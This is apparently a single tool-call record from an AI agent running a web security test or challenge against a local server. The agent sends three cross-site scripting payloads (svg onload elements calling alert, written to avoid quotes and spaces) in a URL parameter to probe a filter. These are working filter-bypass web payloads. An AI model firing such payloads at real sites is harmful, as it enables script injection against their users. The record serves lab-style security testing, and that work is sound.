# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用不含单引号和空格的 svg/onload 载荷尝试弹出 XSS 字符串","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-body-size":4096,"max-requests":3,"method":"GET","query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32923/page","variables":{"payload":["\u003csvg/onload=alert(\"XSS\")\u003e","\u003csvg/onload=alert(/XSS/.source)\u003e","\u003csvg/onload=alert(`XSS`)\u003e"]}},"identifier":"svg_onload_alert_xss_variants"}
```

